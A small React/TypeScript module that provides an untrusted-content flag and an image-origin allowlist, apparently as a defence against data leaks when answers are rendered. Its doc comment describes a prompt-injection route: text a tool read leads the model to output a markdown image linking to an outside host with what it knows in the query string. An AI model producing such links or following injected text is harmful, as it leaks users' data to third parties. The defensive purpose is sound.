import { createContext, useContext, type ReactNode } from "react";

import type { PictureOrigins } from "../core";

/**
 * Whether the answers may repeat what a stranger wrote (letters, reviews, web pages that a tool read). Such a text can talk the model into
 * `![](https://elsewhere/?q=<what it knows>)`, and a picture is fetched without a press: the data is gone when the answer is drawn.
 */
const Untrusted = createContext(false);

export function UntrustedContentProvider({ on, children }: { on: boolean; children: ReactNode }) {
  return <Untrusted.Provider value={on}>{children}</Untrusted.Provider>;
}

export const useUntrustedContent = (): boolean => useContext(Untrusted);

/** The origins beside the page's own that pictures may come from. None without a provider. */
const Origins = createContext<PictureOrigins>([]);

export function PictureOriginsProvider({ origins, children }: { origins: readonly string[]; children: ReactNode }) {
  return <Origins.Provider value={origins}>{children}</Origins.Provider>;
}

export const usePictureOrigins = (): PictureOrigins => useContext(Origins);
